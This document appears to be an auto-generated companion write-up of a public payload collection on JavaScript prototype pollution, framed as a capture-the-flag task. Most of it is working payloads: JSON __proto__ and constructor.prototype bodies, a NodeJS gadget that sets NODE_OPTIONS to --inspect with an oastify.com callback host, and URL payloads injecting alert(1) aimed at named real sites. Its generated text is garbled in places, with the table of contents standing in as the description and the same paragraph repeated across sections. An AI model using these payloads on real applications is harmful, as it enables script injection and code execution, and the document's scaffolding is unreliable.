# Prototype Pollution

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D34D457C1AE70523`
> Repository: swisskyrepo/PayloadsAllTheThings
> Original path: Prototype Pollution/README.md
> Source: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Prototype%20Pollution/README.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Tools Methodology Examples Manual Testing Prototype Pollution via JSON Input Prototype Pollution in URL Prototype Pollution Payloads Prototype Pollution Gadgets Labs References

## Concept

Tools Methodology Examples Manual Testing Prototype Pollution via JSON Input Prototype Pollution in URL Prototype Pollution Payloads Prototype Pollution Gadgets Labs References

## Objective

Reproduce the documented solution for Prototype Pollution and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Methodology
- Methodology (command 2)
- Methodology (command 3)
- Prototype Pollution via JSON Input

## Tools

burpsuite, netcat

## Phases

### analysis: Methodology

In JavaScript, prototypes are what allow objects to inherit features from other objects. If an attacker is able to add or modify properties of Object.prototype, they can essentially affect all objects that inherit from that prototype, potentially leading to various kinds of security risks.

```js
var myDog = new Dog();
```

### analysis: Methodology (command 2)

In JavaScript, prototypes are what allow objects to inherit features from other objects. If an attacker is able to add or modify properties of Object.prototype, they can essentially affect all objects that inherit from that prototype, potentially leading to various kinds of security risks.

```js
// Points to the function "Dog"
myDog.constructor;
```

### analysis: Methodology (command 3)

In JavaScript, prototypes are what allow objects to inherit features from other objects. If an attacker is able to add or modify properties of Object.prototype, they can essentially affect all objects that inherit from that prototype, potentially leading to various kinds of security risks.

```js
// Points to the class definition of "Dog"
myDog.constructor.prototype;
myDog.__proto__;
myDog["__proto__"];
```

### analysis: Prototype Pollution via JSON Input

You can access the prototype of any object via the magic property proto. The JSON.parse() function in JavaScript is used to parse a JSON string and convert it into a JavaScript object. Typically it is a sink function where prototype pollution can happen. Asynchronous payload for NodeJS. Polluting the prototype via the constructor property instead.

```js
{
    "__proto__": {
        "evilProperty": "evilPayload"
    }
}
```

### analysis: Prototype Pollution via JSON Input (command 2)

You can access the prototype of any object via the magic property proto. The JSON.parse() function in JavaScript is used to parse a JSON string and convert it into a JavaScript object. Typically it is a sink function where prototype pollution can happen. Asynchronous payload for NodeJS. Polluting the prototype via the constructor property instead.

```js
{
  "__proto__": {
    "argv0":"node",
    "shell":"node",
    "NODE_OPTIONS":"--inspect=payload\"\".oastify\"\".com"
  }
}
```

### analysis: Prototype Pollution via JSON Input (command 3)

You can access the prototype of any object via the magic property proto. The JSON.parse() function in JavaScript is used to parse a JSON string and convert it into a JavaScript object. Typically it is a sink function where prototype pollution can happen. Asynchronous payload for NodeJS. Polluting the prototype via the constructor property instead.

```js
{
    "constructor": {
        "prototype": {
            "foo": "bar",
            "json spaces": 10
        }
    }
}
```

### analysis: Prototype Pollution in URL

Example of Prototype Pollution payloads found in the wild.

```bash
https://victim.com/#a=b&__proto__[admin]=1
https://example.com/#__proto__[xxx]=alert(1)
http://server/servicedesk/customer/user/signup?__proto__.preventDefault.__proto__.handleObj.__proto__.delegateTarget=%3Cimg/src/onerror=alert(1)%3E
https://www.apple.com/shop/buy-watch/apple-watch?__proto__[src]=image&__proto__[onerror]=alert(1)
https://www.apple.com/shop/buy-watch/apple-watch?a[constructor][prototype]=image&a[constructor][prototype][onerror]=alert(1)
```

### analysis: Prototype Pollution Payloads

Perform the documented Prototype Pollution Payloads step.

**Expected:** Object.__proto__["evilProperty"]="evilPayload"
Object.__proto__.evilProperty="evilPayload"
Object.constructor.prototype.evilProperty="evilPayload"
Object.constructor["prototype"]["evilProperty"]="evilPayload"
{"__proto__": {"evilProperty": "evilPayload"}}
{"__proto__.name":"test"}
x[__proto__][abaeead] = abaeead
x.__proto__.edcbcab = edcbcab
__proto__[eedffcb] = eedffcb
__proto__.baaebfc = baaebfc
?__proto__[test]=test

## Source

- Repository: `swisskyrepo/PayloadsAllTheThings`
- Path: `Prototype Pollution/README.md`
- Commit: `08ea40e77db3f42ef8f20c65196f3936a19b6c86`
- URL: https://github.com/swisskyrepo/PayloadsAllTheThings/blob/08ea40e77db3f42ef8f20c65196f3936a19b6c86/Prototype%20Pollution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
